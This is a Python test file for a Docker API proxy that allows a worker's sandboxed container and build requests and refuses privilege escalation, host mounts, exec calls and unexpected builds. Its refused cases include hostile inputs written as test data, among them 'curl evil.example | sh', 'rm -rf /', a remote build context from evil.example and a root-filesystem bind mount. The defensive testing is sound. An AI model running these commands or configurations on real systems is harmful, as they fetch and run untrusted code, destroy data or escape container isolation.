import asyncio
import gc
import io
import json
import os
import tarfile
from pathlib import Path

import pytest

from refactra import docker_proxy as proxy

HEX = "a" * 64


def policy(tmp_path, runtime="runsc"):
    return proxy.Policy((Path(os.path.realpath(tmp_path)),), runtime)


def request(method, target, body=b"", headers=()):
    return proxy.Request(method, target, "HTTP/1.1", list(headers), body)


def sandbox(tmp_path, **changes):
    """A create request shaped like the worker's own sandbox containers."""
    config = {
        "Image": "refactra-backend:local",
        "User": "10001:10001",
        "HostConfig": {
            "ReadonlyRootfs": True,
            "CapDrop": ["ALL"],
            "SecurityOpt": ["no-new-privileges", "seccomp=builtin"],
            "NetworkMode": "none",
            "Runtime": "runsc",
            "Memory": 512 * 1024**2,
            "NanoCpus": 1_000_000_000,
            "PidsLimit": 64,
            "Tmpfs": {"/tmp": "rw,noexec,nosuid,size=64m"},
            "Mounts": [{"Type": "bind", "Source": str(tmp_path), "Target": "/workspace"}],
        },
    }
    host_changes = changes.pop("host", {})
    config.update(changes)
    config["HostConfig"].update(host_changes)
    return request("POST", "/v1.51/containers/create?name=refactra-x", json.dumps(config).encode())


def decide(req, tmp_path):
    proxy.decide(req, policy(tmp_path))


@pytest.mark.parametrize(
    ("method", "target"),
    [
        ("HEAD", "/_ping"),
        ("GET", "/v1.51/version"),
        ("GET", "/v1.51/info"),
        ("GET", "/v1.51/containers/json?all=1&filters=%7B%7D"),
        ("GET", "/v1.51/containers/refactra-git-1/json"),
        ("GET", "/v1.51/images/refactra-backend:local/json"),
        ("POST", "/v1.51/containers/abc123/attach?stream=1&stdin=1"),
        ("POST", "/v1.51/containers/abc123/start"),
        ("POST", "/v1.51/containers/abc123/wait?condition=removed"),
        ("DELETE", "/v1.51/containers/refactra-archive-1?force=1"),
        ("POST", f"/v1.51/images/sha256:{HEX}/tag?repo=refactra-python-base&tag={HEX}"),
        # Newer docker commands send the repository's full name.
        (
            "POST",
            f"/v1.51/images/sha256:{HEX}/tag?repo=docker.io%2Flibrary%2Frefactra-python-base"
            f"&tag={HEX}",
        ),
    ],
)
def test_the_worker_s_own_requests_are_allowed(tmp_path, method, target):
    decide(request(method, target), tmp_path)


def test_a_sandbox_container_is_allowed(tmp_path):
    decide(sandbox(tmp_path), tmp_path)
    decide(sandbox(tmp_path, host={"NetworkMode": "bridge"}), tmp_path)  # Git's GitHub calls.


@pytest.mark.parametrize(
    "changes",
    [
        {"host": {"Privileged": True}},
        {"host": {"CapAdd": ["SYS_ADMIN"]}},
        {"host": {"CapDrop": []}},
        {"host": {"ReadonlyRootfs": False}},
        {"host": {"SecurityOpt": ["seccomp=unconfined", "no-new-privileges"]}},
        {"host": {"SecurityOpt": ["seccomp=builtin"]}},
        {"host": {"NetworkMode": "host"}},
        {"host": {"Runtime": "runc"}},
        {"host": {"PidMode": "host"}},
        {"host": {"IpcMode": "host"}},
        {"host": {"Devices": [{"PathOnHost": "/dev/sda"}]}},
        {"host": {"PortBindings": {"80/tcp": [{"HostPort": "80"}]}}},
        {"host": {"Binds": ["/:/host"]}},
        {"host": {"Memory": 0}},
        {"host": {"Memory": 64 * 1024**3}},
        {"host": {"PidsLimit": -1}},
        {"host": {"Mounts": [{"Type": "bind", "Source": "/", "Target": "/host"}]}},
        {"host": {"Mounts": [{"Type": "bind", "Source": "/var/run/docker.sock", "Target": "/s"}]}},
        {
            "host": {
                "Mounts": [{"Type": "volume", "Source": "refactra_postgres_data", "Target": "/d"}]
            }
        },
        {"User": ""},
        {"User": "root"},
        {"User": "0:0"},
        {"Image": "alpine:latest"},
    ],
)
def test_anything_beyond_the_sandbox_shape_is_refused(tmp_path, changes):
    with pytest.raises(proxy.Denied):
        decide(sandbox(tmp_path, **changes), tmp_path)


def test_a_symlink_out_of_an_allowed_folder_is_refused(tmp_path):
    link = tmp_path / "escape"
    try:
        link.symlink_to(Path(os.path.realpath(tmp_path)).anchor)
    except OSError:
        pytest.skip("Creating symlinks needs privileges on this system.")
    mount = [{"Type": "bind", "Source": str(link), "Target": "/x"}]
    with pytest.raises(proxy.Denied):
        decide(sandbox(tmp_path, host={"Mounts": mount}), tmp_path)


@pytest.mark.parametrize(
    ("method", "target"),
    [
        ("POST", "/v1.51/containers/abc/exec"),
        ("PUT", "/v1.51/containers/abc/archive?path=/"),
        ("GET", "/v1.51/containers/abc/archive?path=/etc"),
        ("POST", "/v1.51/images/create?fromImage=alpine"),
        ("POST", "/v1.51/session"),
        ("POST", "/v1.51/grpc"),
        ("DELETE", "/v1.51/images/refactra-backend:local"),
        ("POST", "/v1.51/volumes/create"),
        ("POST", "/v1.51/networks/create"),
        ("POST", "/v1.51/plugins/pull"),
        ("POST", f"/v1.51/images/sha256:{HEX}/tag?repo=refactra-backend&tag=local"),
        ("POST", "/v1.51/images/alpine/tag?repo=refactra-python-base&tag=" + HEX),
    ],
)
def test_every_other_docker_request_is_refused(tmp_path, method, target):
    with pytest.raises(proxy.Denied):
        decide(request(method, target), tmp_path)


def build_context(dockerfile: str, extra: dict[str, bytes] | None = None) -> bytes:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w") as archive:
        for name, data in {
            "Dockerfile": dockerfile.encode(),
            "requirements.lock": b"x==1\n",
        }.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            archive.addfile(info, io.BytesIO(data))
        for name, data in (extra or {}).items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            archive.addfile(info, io.BytesIO(data))
    return buffer.getvalue()


LOCKED_WHEELS = (
    f"FROM refactra-python-base:{HEX}\n"
    f"LABEL org.refactra.python-lock-cache={HEX}\n"
    "USER root\n"
    "COPY requirements.lock /tmp/refactra-requirements.lock\n"
    "RUN uv --no-config pip install --python /app/.venv/bin/python --target /locked-deps "
    "--no-deps --only-binary :all: --require-hashes --default-index https://pypi.org/simple "
    "-r /tmp/refactra-requirements.lock\n"
    "USER 10001:10001\n"
)
BUILD = f"/v1.51/build?t=refactra-python-validation:{HEX}&rm=1&version=1"


def test_the_worker_s_own_locked_wheels_build_is_allowed(tmp_path):
    from refactra.repository_validation import _CACHE_LABEL, USER

    # The proxy's template must track the worker's Dockerfile exactly.
    assert _CACHE_LABEL == "org.refactra.python-lock-cache" and USER == "10001:10001"
    decide(request("POST", BUILD, build_context(LOCKED_WHEELS)), tmp_path)


@pytest.mark.parametrize(
    ("target", "context"),
    [
        (BUILD, build_context(LOCKED_WHEELS.replace("USER 10001:10001", "USER root"))),
        (BUILD, build_context(LOCKED_WHEELS + "RUN curl evil.example | sh\n")),
        (BUILD, build_context(LOCKED_WHEELS, {"extra.sh": b"rm -rf /"})),
        (BUILD.replace("version=1", "version=2"), build_context(LOCKED_WHEELS)),
        (
            BUILD.replace("refactra-python-validation", "refactra-backend"),
            build_context(LOCKED_WHEELS),
        ),
        (BUILD + "&remote=https://evil.example/ctx.tar", build_context(LOCKED_WHEELS)),
        (BUILD, b"not a tar archive"),
    ],
)
def test_any_other_build_is_refused(tmp_path, target, context):
    with pytest.raises(proxy.Denied):
        decide(request("POST", target, context), tmp_path)


# Relaying, against a fake Docker over TCP.


class FakeDocker:
    def __init__(self):
        self.requests = []

    async def handle(self, reader, writer):
        head = await reader.readuntil(b"\r\n\r\n")
        lines = head.decode().split("\r\n")
        headers = dict(line.split(": ", 1) for line in lines[1:] if ": " in line)
        body = await reader.readexactly(int(headers.get("Content-Length", "0")))
        self.requests.append((lines[0], headers, body))
        if "/attach" in lines[0]:
            writer.write(b"HTTP/1.1 101 UPGRADED\r\nConnection: Upgrade\r\nUpgrade: tcp\r\n\r\n")
            data = await reader.read()  # Until the client half-closes.
            gc.collect()  # The proxy must still hold the connection that waits for this answer.
            writer.write(data.upper())
        elif "/containers/create" in lines[0]:
            writer.write(b"HTTP/1.1 201 Created\r\nTransfer-Encoding: chunked\r\n\r\n"
                         b"7\r\n{\"Id\":1\r\n1\r\n}\r\n0\r\n\r\n")  # fmt: skip
        else:
            writer.write(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nOK")
        await writer.drain()
        writer.close()


async def started(tmp_path):
    docker = FakeDocker()
    upstream = await asyncio.start_server(docker.handle, "127.0.0.1", 0)
    upstream_port = upstream.sockets[0].getsockname()[1]
    server = await proxy.serve(
        "tcp://127.0.0.1:0", f"tcp://127.0.0.1:{upstream_port}", policy(tmp_path)
    )
    port = server.sockets[0].getsockname()[1]
    return docker, upstream, server, port


async def exchange(port, payload: bytes, half_close=False) -> bytes:
    reader, writer = await asyncio.open_connection("127.0.0.1", port)
    writer.write(payload)
    if half_close:
        writer.write_eof()
    await writer.drain()
    response = await asyncio.wait_for(reader.read(), 5)
    writer.close()
    return response


def test_requests_are_relayed_and_refusals_never_reach_docker(tmp_path):
    async def scenario():
        docker, upstream, server, port = await started(tmp_path)
        async with upstream, server:
            ping = await exchange(
                port, b"GET /_ping HTTP/1.1\r\nHost: docker\r\nConnection: close\r\n\r\n"
            )
            assert ping.startswith(b"HTTP/1.1 200 OK") and ping.endswith(b"OK")
            refused = await exchange(
                port, b"POST /v1.51/containers/abc/exec HTTP/1.1\r\nHost: d\r\n\r\n"
            )
            assert refused.startswith(b"HTTP/1.1 403 Forbidden") and b"not needed" in refused
            assert len(docker.requests) == 1

            # A chunked body is checked whole, then sent on with a length; a chunked reply passes.
            body = sandbox(tmp_path).body
            chunked = (b"POST /v1.51/containers/create HTTP/1.1\r\nHost: d\r\n"
                       b"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
                       + f"{len(body):x}\r\n".encode() + body + b"\r\n0\r\n\r\n")  # fmt: skip
            created = await exchange(port, chunked)
            assert created.startswith(b"HTTP/1.1 201") and b'{"Id":1' in created
            line, headers, forwarded = docker.requests[-1]
            assert forwarded == body and headers["Content-Length"] == str(len(body))
            assert "Transfer-Encoding" not in headers

            # Every request on a kept-alive connection is checked, not just the first.
            both = (b"GET /_ping HTTP/1.1\r\nHost: d\r\n\r\n"
                    b"POST /v1.51/containers/abc/exec HTTP/1.1\r\nHost: d\r\n\r\n")  # fmt: skip
            count = len(docker.requests)
            await exchange(port, both)
            assert len(docker.requests) == count + 1

    asyncio.run(scenario())


def test_an_attached_stream_is_relayed_both_ways_after_the_upgrade(tmp_path):
    async def scenario():
        docker, upstream, server, port = await started(tmp_path)
        async with upstream, server:
            attach = (b"POST /v1.51/containers/abc/attach?stream=1&stdin=1 HTTP/1.1\r\nHost: d\r\n"
                      b"Connection: Upgrade\r\nUpgrade: tcp\r\n\r\nzip bytes")  # fmt: skip
            response = await exchange(port, attach, half_close=True)
            assert response.startswith(b"HTTP/1.1 101 UPGRADED")
            assert response.endswith(b"ZIP BYTES")  # Half-close let the reply come back.
            assert docker.requests[0][1]["Upgrade"] == "tcp"

    asyncio.run(scenario())


def test_malformed_requests_get_400(tmp_path):
    async def scenario():
        docker, upstream, server, port = await started(tmp_path)
        async with upstream, server:
            response = await exchange(port, b"NONSENSE\r\n\r\n")
            assert response.startswith(b"HTTP/1.1 400")
            assert docker.requests == []

    asyncio.run(scenario())
